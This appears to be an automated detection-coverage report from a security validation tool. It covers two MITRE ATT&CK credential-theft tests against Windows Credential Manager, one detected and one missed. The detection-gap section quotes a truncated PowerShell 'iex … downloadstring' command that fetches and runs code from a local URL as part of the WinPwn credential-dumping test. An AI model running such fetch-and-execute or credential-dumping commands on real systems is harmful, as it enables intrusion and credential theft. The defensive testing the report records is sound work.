# TTPnt Security Validation Report

**Execution Timestamp:** `2026-12-12T18:00:26.433275`
**Execution Mode:** `NATIVE`
**Overall Coverage:** `50.0%` (1/2 Commands/Tests Detected)

---

## Technique Coverage Matrix
| Technique | Name / Test | Status | Evidence / Channel |
| :--- | :--- | :---: | :--- |
| `T1555.004` | **Credentials from Password Stores: Windows Credential Manager**<br>_Access Saved Credentials via VaultCmd_ | DETECTED | `Microsoft-Windows-Sysmon/Operational` (Event ID 1) |
| `T1555.004` | **Credentials from Password Stores: Windows Credential Manager**<br>_WinPwn - Loot local Credentials - Invoke-WCMDump_ | MISSED | `Microsoft-Windows-PowerShell/Operational` (Event ID 4104) |

---

## Identified Detection Gaps

The following commands/tests failed to trigger required Sigma rule matches:

- **`T1555.004`** (Credentials from Password Stores: Windows Credential Manager — _WinPwn - Loot local Credentials - Invoke-WCMDump_) (`iex(new-object net.webclient).downloadstring('http://127.0.0.1:59999/ttpnt_safe_`) — Missing rule match in `Microsoft-Windows-PowerShell/Operational` [rec 65245]